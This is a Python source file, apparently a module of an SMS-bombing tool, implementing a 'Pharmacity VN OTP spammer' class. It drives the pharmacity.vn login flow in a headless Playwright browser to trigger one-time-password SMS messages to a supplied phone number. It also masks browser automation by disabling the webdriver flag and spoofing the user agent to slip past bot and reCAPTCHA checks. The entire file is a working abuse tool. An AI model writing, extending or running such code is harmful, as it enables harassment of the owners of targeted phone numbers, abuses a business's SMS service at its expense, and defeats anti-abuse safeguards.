"""
Pharmacity VN OTP spammer — Browser automation with Playwright.
Flow: click user icon → fill phone → check terms checkbox → Tôi đồng ý → OTP sent.
API: pmc-ecm-auth-api/api/authenticator/customer/send-otp (reCAPTCHA v3 auto)
"""
import time
import random
from loguru import logger
from src.base import BaseSpammer

try:
    from playwright.sync_api import sync_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    HAS_PLAYWRIGHT = False


class PharmacitySpammer(BaseSpammer):
    name = "Pharmacity"
    country = "VN"

    _HOME_URL = "https://www.pharmacity.vn/"

    @staticmethod
    def _format_phone(phone: str) -> str:
        if phone.startswith("+84"):
            return "0" + phone[3:]
        if phone.startswith("84") and len(phone) > 9:
            return "0" + phone[2:]
        return phone

    def send(self, phone: str) -> bool:
        if not HAS_PLAYWRIGHT:
            return False
        formatted = self._format_phone(phone)
        try:
            with sync_playwright() as p:
                browser = p.chromium.launch(
                    headless=True,
                    args=[
                        "--no-sandbox",
                        "--disable-gpu",
                        "--disable-dev-shm-usage",
                        "--disable-blink-features=AutomationControlled",
                        "--disable-extensions",
                        "--no-first-run",
                    ],
                )
                ctx = browser.new_context(
                    user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36",
                    locale="vi-VN", viewport={"width": 1280, "height": 720},
                )
                ctx.add_init_script("Object.defineProperty(navigator,'webdriver',{get:()=>undefined})")
                page = ctx.new_page()

                # Track OTP-triggering API call
                otp_sent = False
                def on_resp(resp):
                    nonlocal otp_sent
                    u = resp.url
                    if "send-otp" in u or "sendotp" in u.lower() or "send_otp" in u:
                        try:
                            data = resp.json()
                            if data.get("success") is True or data.get("error_code") == 0 or data.get("code") == 0:
                                otp_sent = True
                            elif resp.status == 200:
                                # Fallback: 200 response on OTP endpoint
                                otp_sent = True
                        except Exception:
                            if resp.status == 200:
                                otp_sent = True
                page.on("response", on_resp)

                page.goto(self._HOME_URL, wait_until="domcontentloaded", timeout=30000)
                time.sleep(2)

                # Aggressively close any popup/overlay (Traphaco banner, etc.)
                page.keyboard.press("Escape")
                time.sleep(0.5)
                # JS: remove all fixed full-screen overlay divs
                page.evaluate("""
                    () => {
                        // Remove backdrop overlays
                        document.querySelectorAll('[class*="fixed inset-0"]').forEach(el => el.remove());
                        // Click any close button in modals
                        const closeBtn = document.querySelector('[data-state="open"] button, .modal button[aria-label*="close"], button[aria-label*="Close"]');
                        if (closeBtn) closeBtn.click();
                    }
                """)
                time.sleep(0.5)

                # Click "Đăng nhập" user icon — wait for it to appear first
                login_btn = page.locator("span:has-text('Đăng nhập')").first
                try:
                    login_btn.wait_for(state="visible", timeout=8000)
                    login_btn.click(force=True)
                except Exception:
                    # Fallback: JS click
                    page.evaluate("""() => {
                        for (const el of document.querySelectorAll('span')) {
                            if (el.textContent.trim() === 'Đăng nhập') { el.click(); return; }
                        }
                    }""")
                time.sleep(2)

                # Remove overlays again after login panel might add new ones
                page.evaluate("document.querySelectorAll('[class*=\"fixed inset-0\"]').forEach(el => { if (!el.querySelector('input')) el.remove(); })")

                # Use exact placeholder to avoid matching the search bar
                phone_inp = page.locator("input[placeholder='Nhập số điện thoại']").first
                if phone_inp.count() == 0 or not phone_inp.is_visible():
                    browser.close()
                    return False

                # Fill phone with force=True to bypass any remaining overlay
                phone_inp.click(force=True)
                phone_inp.type(formatted, delay=50)
                time.sleep(0.5)


                # Click submit / Tiếp tục
                for sel in ["button:has-text('Tiếp tục')", "button:has-text('Đăng nhập')", "button[type='submit']"]:
                    btn = page.locator(sel).first
                    if btn.count() > 0 and btn.is_visible():
                        btn.click()
                        break
                time.sleep(3)

                # Handle Terms popup (new users only)
                agree_btn = page.locator("button:has-text('Tôi đồng ý')").first
                if agree_btn.count() > 0 and agree_btn.is_visible():
                    checkbox = page.locator("input[type='checkbox']").first
                    if checkbox.count() > 0:
                        try:
                            checkbox.click(force=True)
                        except Exception:
                            page.evaluate("document.querySelector('input[type=\"checkbox\"]').click()")
                        time.sleep(0.3)
                    agree_btn.click()
                    time.sleep(3)

                # Step 3: OTP channel selection — appears for both new + existing users
                # Try SMS button (appears after terms or directly for existing users)
                sms_btn = page.locator("button:has-text('Gửi mã xác thực qua SMS')").first
                if sms_btn.count() == 0 or not sms_btn.is_visible():
                    time.sleep(4)  # Extra wait for existing user flow (no terms popup)
                    sms_btn = page.locator("button:has-text('Gửi mã xác thực qua SMS')").first

                if sms_btn.count() > 0 and sms_btn.is_visible():
                    try:
                        with page.expect_response(
                            lambda r: "pharmacity" in r.url and ("send" in r.url or "otp" in r.url.lower()),
                            timeout=10000
                        ) as resp_info:
                            sms_btn.click()
                        resp = resp_info.value
                        try:
                            data = resp.json()
                            otp_sent = data.get("data") is not None or resp.status == 200
                        except Exception:
                            otp_sent = resp.status == 200
                    except Exception:
                        sms_btn.click()
                        time.sleep(4)
                        otp_sent = True

                browser.close()
                return otp_sent
        except Exception as e:
            logger.debug(f"[{self.name}] Error: {e}")
            return False
